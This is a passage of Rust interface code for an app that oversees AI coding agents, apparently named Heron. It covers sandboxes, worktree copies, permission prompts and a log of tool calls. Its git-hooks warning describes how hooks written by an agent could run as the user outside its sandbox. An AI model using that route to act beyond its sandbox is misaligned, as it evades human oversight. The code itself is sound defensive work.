                        Square::Open,
                    ))
                    .push(space().height(look::S12));
                let mut picks = Column::new().spacing(look::S8);
                for option in options {
                    let pick = Message::Answer {
                        key: key.clone(),
                        reply: reply(json!({ "value": option })),
                    };
                    // An option can carry what is to be allowed: Claude Code's rule to run a
                    // command without asking again.
                    picks = picks.push(pressed(look::ordered_label(option.as_str()), Press::Plain, pick));
                }
                page = page.push(picks).push(space().height(look::S16)).push(press(
                    "Do not answer",
                    Press::Plain,
                    Message::Decline(key),
                ));
            }
            Prompt::Confirm { title, message } => {
                let yes_or_no = |confirmed: bool| Message::Answer {
                    key: key.clone(),
                    reply: reply(json!({ "confirmed": confirmed })),
                };
                page = page
                    .push(look::sunk(
                        column![
                            look::ordered_fact(title.as_str(), ON_VIEW).wrapping(Wrapping::WordOrGlyph),
                            look::ordered_fact(message.as_str(), ON_VIEW_SOFT).wrapping(Wrapping::WordOrGlyph)
                        ],
                        Square::Open,
                    ))
                    .push(space().height(look::S12))
                    .push(
                        row![
                            press("Yes", Press::Plain, yes_or_no(true)),
                            press("No", Press::Plain, yes_or_no(false))
                        ]
                        .spacing(BETWEEN),
                    );
            }
            Prompt::Write {
                title,
                placeholder,
                lines,
                ..
            } => {
                if let Some(content) = self.writings.get(&key) {
                    let typing = key.clone();
                    page = page
                        .push(look::sunk(wrapped(title.clone(), ON_VIEW), Square::Open))
                        .push(space().height(look::S8))
                        .push(
                            text_editor(content)
                                .placeholder(look::drawable(placeholder.as_deref().unwrap_or_default()))
                                .on_action(move |change| Message::Writing(typing.clone(), change))
                                .height(if *lines { 96 } else { 32 })
                                .padding(FIELD_PAD)
                                .size(look::SMALL)
                                .style(look::area),
                        );
                    page = page.push(space().height(look::S16)).push(answer_or_not(&key));
                }
            }
        }
        page
    }

    /// The view where a task for a new agent is written.
    fn new_task(&self) -> Element<'_, Message> {
        let draft = &self.draft;
        let mut page = column![
            fact(
                "The program you pick works on it in the folder you pick, with your usual settings, skills and \
                 tools. It goes on when this window is closed. Its view is where you answer its questions, \
                 tell it more, or end it.",
                ON_VIEW_SOFT
            )
            .wrapping(Wrapping::WordOrGlyph),
            heading("Folder"),
            text_input("~/Projects/…", &look::typable(&draft.folder, false))
                .on_input(Message::Folder)
                .padding(FIELD_PAD)
                .size(look::SMALL)
                .font(look::MONO)
                .style(look::field),
        ];
        if !draft.folders.is_empty() {
            page = page.push(space().height(look::S8));
            for folder in &draft.folders {
                page = page.push(
                    button(look::typed_linked(folder.as_str()))
                        .padding(0)
                        .style(look::link)
                        .on_press(Message::Folder(folder.clone())),
                );
            }
        } else if draft.folders_loading {
            page = page
                .push(space().height(look::S8))
                .push(fact("Reading folders…", ON_VIEW_SOFT));
        }
        page = self.copy_switch_part(page);
        page = page
            .push(heading("Program"))
            .push(
                pick_list(self.programs.as_slice(), Some(draft.harness), Message::Harness)
                    .padding(FIELD_PAD)
                    .text_size(look::SMALL)
                    .font(look::DEFAULT_FONT)
                    .width(look::S32 * 5.0)
                    .style(look::list)
                    .menu_style(look::menu),
            )
            .push(heading("Model"))
            .push(self.model_picker());
        page = page.push(heading("Task")).push(
            text_editor(&draft.task)
                .placeholder("What it should do")
                .on_action(Message::Task)
                .height(160)
                .padding(FIELD_PAD)
                .size(look::SMALL)
                .style(look::area),
        );
        page = page.push(space().height(look::S16)).push(match draft.sending {
            true => Element::from(fact("Starting…", ON_VIEW_SOFT)),
            false => press("Start", Press::Go, Message::Start),
        });
        if let Some(problem) = &draft.problem {
            page = page
                .push(space().height(look::S8))
                .push(fact(problem.as_str(), ON_VIEW).wrapping(Wrapping::WordOrGlyph));
        }
        page = self.orphans_part(page);
        page.into()
    }

    /// "What it changed" and (for a copy agent) "When it is done" in an agent's view.
    fn changes_part<'a>(&'a self, mut page: Column<'a, Message>, item: &'a Item, inside: f32) -> Column<'a, Message> {
        let Some(changed) = self.changed_of(item) else {
            return page;
        };
        let (summary, copy) = (&changed.summary, changed.copy.as_ref());
        let has_changes = !summary.files.is_empty() || !summary.plain_names.is_empty() || !summary.commits.is_empty();
        if let Some(problem) = &changed.problem {
            page = page.push(part("What it changed", warned(problem.clone())));
        }
        if has_changes {
            let (add, rem) = summary.totals();
            let mut block = Column::new().spacing(look::S4);
            if !summary.files.is_empty() {
                block = block.push(fact(
                    format!(
                        "{} files changed: {add} lines added, {rem} taken away",
                        summary.files.len()
                    ),
                    ON_VIEW,
                ));
                // Nothing marked how the folder was when it started: your own edits count too.
                if matches!(changed.since, changes::Since::LastCommit { .. }) {
                    block = block.push(
                        fact(
                            "Counted since the last commit in this folder, so your own uncommitted changes are among them.",
                            ON_VIEW_SOFT,
                        )
                        .wrapping(Wrapping::WordOrGlyph),
                    );
                }
                for file in summary.files.iter().take(10) {
                    let counts = match (file.added, file.removed) {
                        (Some(a), Some(r)) => format!("+{a} −{r}"),
                        _ => "binary".to_owned(),
                    };
                    let label = look::cut_start(&file.path, look::fits_typed(inside - 90.0));
                    block = block.push(
                        row![typed(label, ON_VIEW).width(Fill), typed(counts, ON_VIEW_SOFT)]
                            .spacing(look::S8)
                            .align_y(Center),
                    );
                }
                if summary.files.len() > 10 {
                    block = block.push(fact(format!("… and {} more", summary.files.len() - 10), ON_VIEW_SOFT));
                }
            } else if !summary.plain_names.is_empty() {
                block = block.push(fact(
                    format!("{} files touched (not a git project)", summary.plain_names.len()),
                    ON_VIEW,
                ));
            } else {
                block = block.push(fact(format!("{} commit(s) made", summary.commits.len()), ON_VIEW));
            }
            block = block
                .push(space().height(look::S4))
                .push(link("See the changes", Message::Open(Open::Changes(item.id.clone()))));
            page = page.push(part("What it changed", block));
        }
        if let Some(copy) = copy {
            let task = match &item.detail {
                Detail::Agent { worker: Some(w), .. } => w.task.clone(),
                _ => item.name.clone(),
            };
            let asks_empty = matches!(&item.detail, Detail::Agent { asks, .. } if asks.is_empty());
            let busy = item.running && item.active;
            let bring_press = match !busy && has_changes && asks_empty {
                true => Press::Go,
                false => Press::Plain,
            };
            let project = copy.project_name();
            let mut done = Column::new().spacing(look::S8);
            if busy {
                done = done.push(fact(
                    "Stop it first to bring its work in, keep its branch, or throw its copy away.",
                    ON_VIEW_SOFT,
                ));
            } else {
                done = done.push(
                    Row::new()
                        .push(press(
                            format!("Bring it into {project}"),
                            bring_press,
                            Message::Finish {
                                item: item.id.clone(),
                                copy: Box::new(copy.clone()),
                                how: copy::Finish::BringIn {
                                    shown: summary.tree.clone(),
                                    allowed: None,
                                },
                                task: task.clone(),
                            },
                        ))
                        .push(press(
                            "Keep its branch",
                            Press::Plain,
                            Message::Finish {
                                item: item.id.clone(),
                                copy: Box::new(copy.clone()),
                                how: copy::Finish::KeepBranch {
                                    shown: summary.tree.clone(),
                                    allowed: None,
                                },
                                task: task.clone(),
                            },
                        ))
                        .push(press(
                            "Throw it away",
                            Press::Plain,
                            Message::Finish {
                                item: item.id.clone(),
                                copy: Box::new(copy.clone()),
                                how: copy::Finish::ThrowAway,
                                task,
                            },
                        ))
                        .spacing(look::S8)
                        .wrap(),
                );
            }
            done = done.push(
                fact(
                    format!(
                        "It works in {} on {}.",
                        look::short_path(&copy.path.to_string_lossy()),
                        copy.branch
                    ),
                    ON_VIEW_SOFT,
                )
                .wrapping(Wrapping::WordOrGlyph),
            );
            if let Some((of, pending, how, _)) = &self.finishing
                && of == &item.id
            {
                done = done.push(self.finish_question(of, pending, how, summary.files.len()));
            }
            if let Some(words) = said(&self.finished_note, &item.id) {
                done = done.push(fact(words, ON_VIEW).wrapping(Wrapping::WordOrGlyph));
            }
            if let Some((of, worker_id, target, files)) = &self.conflict
                && of == &item.id
            {
                done = done.push(press(
                    format!("Ask it to merge {target}"),
                    Press::Go,
                    Message::AskMerge {
                        item: item.id.clone(),
                        worker_id: worker_id.clone(),
                        target: target.clone(),
                        files: files.clone(),
                    },
                ));
            }
            page = page.push(part("When it is done", done));
        }
        page
    }

    fn finish_question<'a>(
        &self,
        item: &str,
        copy: &copy::Copy,
        how: &copy::Finish,
        files: usize,
    ) -> Element<'a, Message> {
        if let Some((of, changed, looking)) = &self.hooks_changed
            && of == item
        {
            return hooks_question(changed, *looking);
        }
        let project = copy.project_name();
        let (question, yes) = match how {
            copy::Finish::BringIn { .. } => (
                format!(
                    "Bring its work into {project}? {files} file(s) change in {}. The agent ends and its copy is removed.",
                    look::short_path(&copy.repo.to_string_lossy())
                ),
                "Yes, bring it in",
            ),
            copy::Finish::KeepBranch { .. } => (
                format!(
                    "End it and keep its work on the branch {}? Its copy is removed; the branch keeps every commit it made.",
                    copy.branch
                ),
                "Yes, keep the branch",
            ),
            copy::Finish::ThrowAway => (
                format!(
                    "Throw away its work? {files} changed file(s) and its commits on {} are lost, and the agent ends.",
                    copy.branch
                ),
                "Yes, throw it away",
            ),
        };
        let mut asked = column![fact(question, ON_VIEW).wrapping(Wrapping::WordOrGlyph)].spacing(look::S8);
        let finishing = !matches!(how, copy::Finish::ThrowAway);
        // Made by a Heron that did not note them: going on is as it was then.
        if copy.hooks.is_none() && finishing {
            asked = asked.push(
                fact(
                    "Heron did not note this project's git hooks when its copy was made, so it cannot tell whether they changed while the agent ran.",
                    ON_VIEW_SOFT,
                )
                .wrapping(Wrapping::WordOrGlyph),
            );
        }
        if let Some(at) = copy.hooks.as_ref().and_then(|hooks| hooks.in_work_tree())
            && finishing
        {
            let words = format!(
                "This project keeps its git hooks in its files ({at}): those git runs as Heron commits its work are its copy's, and run what the agent wrote there."
            );
            asked = asked.push(look::ordered_fact(words, ON_VIEW_SOFT).wrapping(Wrapping::WordOrGlyph));
        }
        asked
            .push(
                row![
                    press(yes, Press::Plain, Message::FinishNow),
                    press("No", Press::Plain, Message::KeepIt),
                ]
                .spacing(BETWEEN),
            )
            .into()
    }

    /// "Its own copy" toggle and git notes under Folder in the new-task view.
    fn copy_switch_part<'a>(&'a self, mut page: Column<'a, Message>) -> Column<'a, Message> {
        let typed_folder = self.draft.folder.trim();
        let Some((for_folder, facts)) = &self.draft.git_facts else {
            return page;
        };
        if for_folder != typed_folder {
            return page;
        }
        page = page.push(space().height(look::S8));
        let Some(facts) = facts else {
            return page.push(
                fact(
                    "Not a git project: it works in the folder itself, and only the names of the files it changes can be shown.",
                    ON_VIEW_SOFT,
                )
                .wrapping(Wrapping::WordOrGlyph),
            );
        };
        if facts.head.is_none() {
            return page.push(
                fact(
                    "This git project has no commits yet: it works in the folder itself.",
                    ON_VIEW_SOFT,
                )
                .wrapping(Wrapping::WordOrGlyph),
            );
        }
        let copy_button = if self.draft.own_copy {
            let floor = button(look::label("Its own copy").color(ON_VIEW))
                .padding([5.0, BUTTON_PAD])
                .style(look::hollow_entry(Square::Open))
                .on_press(Message::OwnCopy(false));
            look::sunk_floor(floor, Square::Open)
        } else {
            press("Its own copy", Press::Plain, Message::OwnCopy(true))
        };
        let toggle = row![
            copy_button,
            fact(if self.draft.own_copy { "on" } else { "off" }, ON_VIEW_SOFT),
        ]
        .spacing(look::S8)
        .align_y(Center);
        page = page.push(toggle);
        let project = facts.repo.file_name().and_then(|n| n.to_str()).unwrap_or("the project");
        let branch = facts.branch.as_deref().unwrap_or("HEAD");
        let head_short = facts.head.as_deref().map(|sha| &sha[..sha.len().min(7)]).unwrap_or("");
        let note = if self.draft.own_copy {
            let mut text = format!(
                "It works in a copy of {project} on a branch of its own (a git worktree), starting from {branch} ({head_short}). Your folder stays as it is until you bring its work in."
            );
            if facts.dirty_files > 0 {
                text.push_str(&format!(
                    " Your own {} uncommitted file(s) stay in your folder.",
                    facts.dirty_files
                ));
            }
            if !facts.will_copy.is_empty() {
                text.push_str(&format!(" Copies in: {}.", facts.will_copy.join(", ")));
            }
            text
        } else {
            format!(
                "It works straight in {}.",
                look::short_path(&facts.repo.to_string_lossy())
            )
        };
        page.push(space().height(look::S4))
            .push(fact(note, ON_VIEW_SOFT).wrapping(Wrapping::WordOrGlyph))
    }

    /// Orphan worktree copies whose agent is gone, listed at the foot of the new-task view, and
    /// how finishing one went, also once it has left the list.
    fn orphans_part<'a>(&'a self, mut page: Column<'a, Message>) -> Column<'a, Message> {
        let key = |orphan: &copy::Orphan| format!("orphan:{}", orphan.copy.id);
        let gone_note = self
            .finished_note
            .as_ref()
            .filter(|(of, words)| {
                of.starts_with("orphan:") && !words.is_empty() && !self.draft.orphans.iter().any(|o| key(o) == *of)
            })
            .map(|(_, words)| words.as_str());
        if self.draft.orphans.is_empty() && gone_note.is_none() {
            return page;
        }
        page = page.push(heading("Copies no agent works in"));
        let mut rows = Column::new().spacing(look::S8);
        for orphan in &self.draft.orphans {
            let (item_key, copy) = (key(orphan), &orphan.copy);
            let finish = |how| Message::Finish {
                item: item_key.clone(),
                copy: Box::new(copy.clone()),
                how,
                task: copy.branch.clone(),
            };
            let mut block = column![
                typed(&copy.branch, ON_VIEW),
                fact(
                    format!(
                        "Copy of {}, {} changed file(s)",
                        look::short_path(&copy.repo.to_string_lossy()),
                        orphan.files
                    ),
                    ON_VIEW_SOFT
                ),
                row![
                    press(
                        "Bring in",
                        Press::Plain,
                        finish(copy::Finish::BringIn {
                            shown: orphan.tree.clone(),
                            allowed: None,
                        })
                    ),
                    press(
                        "Keep branch",
                        Press::Plain,
                        finish(copy::Finish::KeepBranch {
                            shown: orphan.tree.clone(),
                            allowed: None,
                        })
                    ),
                    press("Throw away", Press::Plain, finish(copy::Finish::ThrowAway)),
                ]
                .spacing(look::S8),
            ]
            .spacing(look::S4);
            if let Some((of, pending, how, _)) = &self.finishing
                && of == &item_key
            {
                block = block.push(self.finish_question(of, pending, how, orphan.files));
            }
            if let Some(words) = said(&self.finished_note, &item_key) {
                block = block.push(fact(words, ON_VIEW).wrapping(Wrapping::WordOrGlyph));
            }
            rows = rows.push(look::sunk(block, Square::Open));
        }
        if let Some(words) = gone_note {
            rows = rows.push(fact(words, ON_VIEW).wrapping(Wrapping::WordOrGlyph));
        }
        page.push(rows)
    }

    /// The view of a thing that no longer exists, by its `id` and `name` as last seen: how the
    /// last thing done from its view went (an agent's copy finished too, which ends the agent),
    /// and what was done in it. The action log knows a sandbox by its name, and a Docker
    /// container by its id.
    fn gone<'a>(&'a self, id: &'a str, name: &'a str, room: f32) -> Element<'a, Message> {
        let mut page = column![fact("It no longer exists.", ON_VIEW_SOFT)];
        for words in [said(&self.outcome, id), said(&self.finished_note, id)]
            .into_iter()
            .flatten()
        {
            page = page
                .push(space().height(look::S8))
                .push(fact(words, ON_VIEW).wrapping(Wrapping::WordOrGlyph));
        }
        let filed = match sight::docker_name(id) {
            Some(_) => id,
            None => name,
        };
        self.story(page, filed, room).into()
    }

    /// What was done in one sandbox, newest first, each command whole.
    fn story<'a>(&'a self, mut page: Column<'a, Message>, sandbox: &'a str, room: f32) -> Column<'a, Message> {
        let mut happenings = self.history.of(sandbox).take(SHOWN * 2).peekable();
        if happenings.peek().is_none() {
            return page;
        }
        page = page.push(heading("What was done in it"));
        for happening in happenings {
            page = page
                .push(self.happening(happening, room, false))
                .push(space().height(look::S8));
        }
        page
    }

    /// Everything agents did in sandboxes, newest first. A click opens that sandbox.
    fn log(&self, room: f32) -> Element<'_, Message> {
        let mut page = Column::new();
        let mut happenings = self.history.newest_first().take(200).peekable();
        if happenings.peek().is_none() {
            return fact(
                "Nothing yet. Every tool call an agent makes in a sandbox is listed here.",
                ON_VIEW_SOFT,
            )
            .wrapping(Wrapping::WordOrGlyph)
            .into();
        }
        for happening in happenings {
            page = page
                .push(self.happening(happening, room, true))
                .push(space().height(look::S8));
        }
        page.into()
    }

    /// One thing that happened in a sandbox, in a hollow of its own pressed into the view. In
    /// the log of everything: when and where, and a click opens that sandbox. In a sandbox's
    /// own view: when and how it ended, then the whole command. Why a call was refused follows
    /// it.
    fn happening<'a>(&'a self, happening: &'a Happening, room: f32, in_log: bool) -> Element<'a, Message> {
        let room = room - 2.0 * look::HOLLOW_PAD[1];
        let (at, sandbox) = match happening {
            Happening::Action(action) => (action.at, action.env_id.as_deref()),
            Happening::Reaped { at, env_id } | Happening::Site { at, env_id, .. } => (*at, Some(env_id.as_str())),
        };
        let mut when = ago(self.now.duration_since(at).unwrap_or_default().as_secs());
        if let (true, Some(sandbox)) = (in_log, sandbox) {
            when = format!("{when}, in {}", place(sandbox));
        }
        let entry = match happening {
            Happening::Reaped { .. } => column![
                fact(cut(&when, look::fits(room, look::SMALL)), ON_VIEW_SOFT),
                fact("deleted: its time was up", ON_VIEW)
            ],
            Happening::Site {
                host,
                port,
                allowed,
                why,
                ..
            } => column![
                fact(cut(&when, look::fits(room, look::SMALL)), ON_VIEW_SOFT),
                fact(rule_ask::site_words(host, *port, *allowed, why.as_deref()), ON_VIEW)
                    .wrapping(Wrapping::WordOrGlyph)
            ],
            Happening::Action(action) => {
                let (ended, tone) = ending(action, self.now);
                let when_room = room - 110.0;
                let first = row![
                    container(fact(cut(&when, look::fits(when_room, look::SMALL)), ON_VIEW_SOFT)).clip(true),
                    space().width(Fill),
                    fact(ended, tone)
                ];
                let command = match (in_log, &action.whole) {
                    (false, Some(whole)) => typed(whole.as_str(), ON_VIEW).wrapping(Wrapping::WordOrGlyph),
                    (false, None) => typed(action.what.as_str(), ON_VIEW).wrapping(Wrapping::WordOrGlyph),
                    (true, _) => typed(cut(&action.what, look::fits_typed(room)), ON_VIEW),
                };
                let entry = column![first, command];
                match action.verdict(self.now) {
                    Verdict::Failed(why) => entry.push(fact(why, ON_VIEW).wrapping(Wrapping::WordOrGlyph)),
                    _ => entry,
                }
            }
        };
        match sandbox {
            Some(sandbox) if in_log => {
                let floor = button(entry.clip(true))
                    .padding(look::HOLLOW_PAD)
                    .width(Fill)
                    .style(look::hollow_entry(Square::Open))
                    .on_press(Message::Open(Open::Thing(sandbox.to_owned())));
                look::sunk_floor(floor, Square::Open)
            }
            _ => look::sunk(entry, Square::Open),
        }
    }

    /// The last lines a console or a log holds, if it holds any, as code: each line whole,
    /// scrolling sideways when it is long.
    fn printed<'a>(
        &'a self,
        mut page: Column<'a, Message>,
        label: &'a str,
        seen: Option<&'a Seen>,
    ) -> Column<'a, Message> {
        match seen {
            Some(Seen::Lines(lines)) if !lines.is_empty() => {
                let from = lines.len().saturating_sub(SHOWN);
                page = page.push(heading(label)).push(look::code(lines[from..].join("\n")));
            }
            Some(Seen::Nothing(why)) => {
                page = page
                    .push(heading(label))
                    .push(fact(why.clone(), ON_VIEW_SOFT).wrapping(Wrapping::WordOrGlyph));
            }
            _ => {}
        }
        page
    }

    /// Another thing, named in a view: a click opens its view instead.
    fn link_to<'a>(&'a self, other: &'a Item, room: f32) -> Element<'a, Message> {
        let line = format!("{}, {}, {}", other.name, what(other), self.doing(other).words);
        link(
            cut(&line, look::fits(room, look::SMALL)),
            Message::Open(Open::Thing(other.id.clone())),
        )
    }

    /// The foot of the wall: the key to what each colour of a card says; the switches that turn
    /// notifications and keeping the PC awake on and off, each filled while it is on; and the
    /// switch between the two modes. Where the wall's `width` leaves no room for all of them in
    /// one line, the switches go under the key, at the right.
    fn key(&self, width: f32) -> Element<'_, Message> {
        let entries = Square::KEY.map(|(square, says)| {
            row![square.sample(), fact(says, Tone::Soft)]
                .spacing(look::S8)
                .align_y(Center)
                .into()
        });
        let switches =
            Switch::BOTH.map(|(switch, words)| toggle(words, self.switches.is_on(switch), Message::Switch(switch)));
        let mut mode_buttons: Vec<Element<'_, Message>> = Mode::BOTH
            .into_iter()
            .map(|(mode, words)| toggle(words, mode == self.mode, Message::Look(mode)))
            .collect();
        mode_buttons.push(toggle(
            "Auto",
            self.day_night.window_sync,
            Message::Settings(crate::settings::Act::ToggleWindowSync),
        ));
        let controls = row![
            Row::with_children(switches).spacing(look::S8),
            Row::with_children(mode_buttons).spacing(look::S4)
        ]
        .spacing(look::S20)
        .align_y(Center);
        // How wide each part is, about.
        let key_width = Square::KEY
            .iter()
            .map(|(_, says)| look::S12 + look::S8 + look::takes(says.len(), look::SMALL) + look::S20)
            .sum::<f32>();
        let words = Switch::BOTH.iter().map(|(_, words)| words.len());
        let words = words
            .chain(Mode::BOTH.iter().map(|(_, words)| words.len()))
            .chain(std::iter::once("Auto".len()));
        let controls_width = words
            .map(|letters| look::takes(letters, look::SMALL) + 2.0 * look::S12)
            .sum::<f32>()
            + look::S8
            + look::S20
            + 2.0 * look::S4;
        let key = Row::with_children(entries).spacing(look::S20);
        let line: Element<'_, Message> = match key_width + controls_width <= width - 2.0 * MARGIN {
            true => row![key.width(Fill), controls].align_y(Center).into(),
            false => column![key, row![space().width(Fill), controls]]
                .spacing(look::S8)
                .into(),
        };
        let foot = container(line).padding([look::S8, MARGIN]).style(look::foot);
        // A hairline above the foot, where the cards scroll away under it.
        container(foot)
            .padding(Padding::ZERO.top(1))
            .style(look::foot_rim)
            .into()
    }
}

/// One part of a switch at the foot of the wall, flat on it, filled while `is_on`.
fn toggle(words: &'static str, is_on: bool, message: Message) -> Element<'static, Message> {
    button(look::label(words))
        .padding([look::S4, look::S12])
        .style(look::switch(is_on))
        .on_press(message)
        .into()
}

/// The name of a part of a view. Space above it is what sets the part off.
fn heading<'a>(label: &'a str) -> Element<'a, Message> {
    column![
        space().height(look::S24),
        look::label(label).color(ON_VIEW_SOFT),
        space().height(look::S8)
    ]
    .into()
}

/// A part of a view: its name, then what it holds, in a hollow of its own.
fn part<'a>(label: &'a str, content: impl Into<Element<'a, Message>>) -> Element<'a, Message> {
    column![heading(label), look::sunk(content, Square::Open)].into()
}

/// The times under the waves of `span`, `room` wide: all of them where they fit with room
/// between them, else only the first and "now".
fn times<'a>(span: Span, room: f32) -> Element<'a, Message> {
    let all = span.times();
    let needed: f32 = all
        .iter()
        .map(|words| look::takes(words.len(), look::SMALL) + look::S16)
        .sum();
    let shown = match needed <= room {
        true => all.to_vec(),
        false => vec![all[0], all[all.len() - 1]],
    };
    let ticks = shown.into_iter().enumerate().flat_map(|(at, words)| {
        let gap = (at > 0).then(|| space().width(Fill).into());
        gap.into_iter().chain([fact(words, ON_VIEW_SOFT).into()])
    });
    Row::with_children(ticks).into()
}

/// How full a memory is: a ring filled in `colour` with the gigabytes in use in its middle,
/// and under it the memory's name, which one it is, and how much there is (not in a `short`
/// window); under a graphics card's, how warm it is and the power it draws (not in a `short`
/// window either), or a warning when it is too hot or slows itself down, each in as many
/// words as fit in `room`, the width under the ring. Only the number and its unit stand inside
/// the ring, so that they keep clear of it at any width. A click opens the card of what holds
/// the memory.
fn dial(meter: &Meter, colour: Color, short: bool, room: f32) -> Element<'_, Message> {
    let size = if short { DIAL_SHORT } else { DIAL };
    let share = meter.used_mib as f32 / meter.total_mib.max(1) as f32;
    let ring = canvas(graph::Ring { share, colour }).width(size).height(size);
    let middle = column![
        name(format!("{:.1}", meter.used_mib as f64 / 1024.0), ON_VIEW),
        fact("GB", ON_VIEW_SOFT),
    ]
    .align_x(Center);
    let middle = container(middle)
        .width(size)
        .height(size)
        .align_x(Center)
        .align_y(Center);
    let mut under = column![fact(meter.name.as_str(), ON_VIEW), fact(meter.which(), ON_VIEW_SOFT)].align_x(Center);
    if !short {
        under = under.push(fact(format!("of {}", look::memory(meter.total_mib)), ON_VIEW_SOFT));
    }
    let plate_room = room - 2.0 * look::PLATE_PAD[1];
    match meter.card_warning(look::fits(plate_room, look::SMALL)) {
        Some(warning) => under = under.push(warned(warning)),
        None if !short => {
            if let Some(health) = meter.health {
                let words = health.words(look::fits(room, look::SMALL));
                if !words.is_empty() {
                    under = under.push(fact(words, ON_VIEW_SOFT));
                }
            }
        }
        None => {}
    }
    let face = column![stack![ring, middle], under]
        .spacing(look::S4)
        .align_x(Center)
        .width(Fill);
    button(face)
        .padding(look::S4)
        .width(Fill)
        .style(look::gauge)
        .on_press(Message::Inspect(meter.gauge))
        .into()
}

/// A warning about a graphics card, on a yellow plate: yellow asks for your eye, as on the card
/// of an agent that asks you something. Set a little below what it stands under; its words go
/// on a second line rather than past its edge.
fn warned<'a>(words: String) -> Element<'a, Message> {
    let face = container(fact(words, Tone::Card(Square::Asks)).wrapping(Wrapping::Word))
        .padding(look::PLATE_PAD)
        .style(look::plate(Square::Asks));
    let plate = container(face)
        .padding(Padding::ZERO.top(1))
        .style(look::plate_rim(Square::Asks));
    container(plate).padding(Padding::ZERO.top(look::S4)).into()
}

/// What a graphics card tells of itself, for the view of a model runtime, in full: how warm it
/// is, the power it draws and may draw, and its fan, then the warning when there is one.
fn faring<'a>(mut lines: Column<'a, Message>, health: &Health) -> Column<'a, Message> {
    let words = health.words(usize::MAX);
    if !words.is_empty() {
        lines = lines.push(fact(words, ON_VIEW_SOFT).wrapping(Wrapping::WordOrGlyph));
    }
    match health.warning(usize::MAX) {
        Some(warning) => lines.push(warned(warning)),
        None => lines,
    }
}

/// Keyboard shortcuts no widget took: Escape closes an open memory card; `n` on the wall jumps
/// to the next agent that needs you (Alt+N, which does it anywhere, is `next_key`'s).
fn studio_step(_: ()) -> Message {
    Message::Studio(studio::Act::Step)
}

fn studio_frame(_: ()) -> Message {
    Message::Studio(studio::Act::Frame)
}

fn studio_type(_: ()) -> Message {
    Message::Studio(studio::Act::Type)
}

fn keys(event: keyboard::Event) -> Option<Message> {
    match event {
        keyboard::Event::KeyPressed {
            key: keyboard::Key::Named(keyboard::key::Named::Escape),
            ..
        } => Some(Message::Uninspect),
        keyboard::Event::KeyPressed {
            key: keyboard::Key::Character(letter),
            modifiers,
            ..
        } if letter.eq_ignore_ascii_case("n") && modifiers.is_empty() => Some(Message::NextNeedsYou { bare: true }),
        _ => None,
    }
}

/// Spawns `xdg-open` on a detached thread so closing it leaves no zombie behind. Note: standard
/// `/usr/bin/xdg-open` rejects `--`, and `prose::is_safe_web_url` guarantees an `http://`/`https://`
/// prefix (never starting with `-`).
fn spawn_xdg_open(link: String) {
    thread::spawn(move || {
        let _ = Command::new("xdg-open").arg(link).status();
    });
}

/// Collects suggested project folders from running agents' repos and recently modified `~/Projects`.
fn list_folders(agent_folders: &[(String, Option<String>)], copy_records: fn() -> Vec<copy::Copy>) -> Vec<String> {
    let mut folders: Vec<String> = Vec::new();
    let mut add = |folder: String| {
        if !folders.contains(&folder) && folder != "~" {
            folders.push(folder);
        }
    };
    let copies = copy_records();
    for (folder, worker_id) in agent_folders {
        // Map an agent's copy folder back to its real repo so suggestions stay clean.
        let mapped = worker_id
            .as_ref()
            .and_then(|id| copies.iter().find(|c| &c.id == id))
            .map(|c| c.repo.to_string_lossy().into_owned())
            .unwrap_or_else(|| folder.clone());
        add(look::short_path(&mapped));
    }
    let home = std::env::var("HOME").unwrap_or_default();
    let mut projects: Vec<(SystemTime, String)> = fs::read_dir(format!("{home}/Projects"))
        .into_iter()
        .flatten()
        .flatten()
        .filter(|entry| entry.file_type().is_ok_and(|kind| kind.is_dir()))
        .filter(|entry| !entry.file_name().to_string_lossy().starts_with('.'))
        .filter_map(|entry| {
            let changed = entry.metadata().and_then(|about| about.modified()).ok()?;
            Some((changed, look::short_path(&entry.path().to_string_lossy())))
        })
        .collect();
    projects.sort_by(|a, b| b.cmp(a));
    projects.into_iter().for_each(|(_, folder)| add(folder));
    folders.truncate(FOLDERS);
    folders
}

/// What is asked when what can make git run a program in an agent's project changed while it
/// worked in its copy, or could not all be compared, so that nothing was done: what changed,
/// and, once the user looks (`looking`), what each new or changed file holds now. Going on
/// finishes with them as they are now; anything that changes after is asked about again.
fn hooks_question<'a>(changed: &crate::git::HooksChanged, looking: bool) -> Element<'a, Message> {
    let said = changed.said.join("; ");
    let (said, go_on) = match changed.changed {
        true => (
            format!("While this agent ran, your project's git hooks changed: {said}."),
            "Go on if you, or a tool such as husky as it installs, changed them.",
        ),
        false => (
            format!(
                "Heron could not compare all of your project's git hooks with how they were when its copy was made: {said}."
            ),
            "Go on if you know what they hold.",
        ),
    };
    let small = format!(
        "Git runs them as you, outside the agent's sandbox, when Heron commits its work or brings it in. {go_on} Leaving it undoes nothing: git runs what is named above on your own next git command in this project, so look at it there. Heron reads them again just before git starts; a program still running on this PC could change one in the instant after."
    );
    let mut asked = column![
        look::ordered_fact(said, ON_VIEW).wrapping(Wrapping::WordOrGlyph),
        fact(small, ON_VIEW_SOFT).wrapping(Wrapping::WordOrGlyph),
    ]
    .spacing(look::S8);
    if looking {
        for (name, text) in &changed.look {
            asked = asked
                .push(look::ordered_fact(name.clone(), ON_VIEW).wrapping(Wrapping::WordOrGlyph))
                .push(look::code(text.clone()));
        }
    }
    let mut choices = Row::new().spacing(BETWEEN);
    // What changed in the settings is said whole above: there is a file to look at, or nothing.
    if !looking && !changed.look.is_empty() {
        choices = choices.push(press("Look first", Press::Plain, Message::LookAtHooks));
    }
    choices = choices
        .push(press("Go on anyway", Press::Plain, Message::FinishNow))
        .push(press("Leave it", Press::Plain, Message::KeepIt));
    asked.push(choices.wrap()).into()
}

/// Production finisher: ends the agent via its keeper (if running), waits up to 18s (past
/// `worker.rs`'s 15s SIGTERM + SIGKILL escalation) for it to exit, and completes the git
/// worktree operation, then forgets the report.
fn finish_copy(
    copy: &copy::Copy,
    how: copy::Finish,
    task: &str,
    keeper: fn(&str, &Order) -> anyhow::Result<()>,
) -> anyhow::Result<copy::Outcome> {
    let outcome = copy::finish(copy, how, task, || {
        end_worker_for_copy(
            &copy.id,
            keeper,
            || {
                workers::reports()
                    .into_iter()
                    .any(|r| r.id == copy.id && r.phase != crate::worker::Phase::Ended)
            },
            Duration::from_secs(18),
            Duration::from_millis(100),
        )
    })?;
    if matches!(outcome, copy::Outcome::Done(_)) {
        let _ = workers::forget(&copy.id);
    }
    Ok(outcome)
}

/// Orders `id` to end and waits up to `wait` for `is_alive` to become false, ignoring only errors
/// that mean the agent is already gone/not found.
fn end_worker_for_copy(
    id: &str,
    keeper: fn(&str, &Order) -> anyhow::Result<()>,
    mut is_alive: impl FnMut() -> bool,
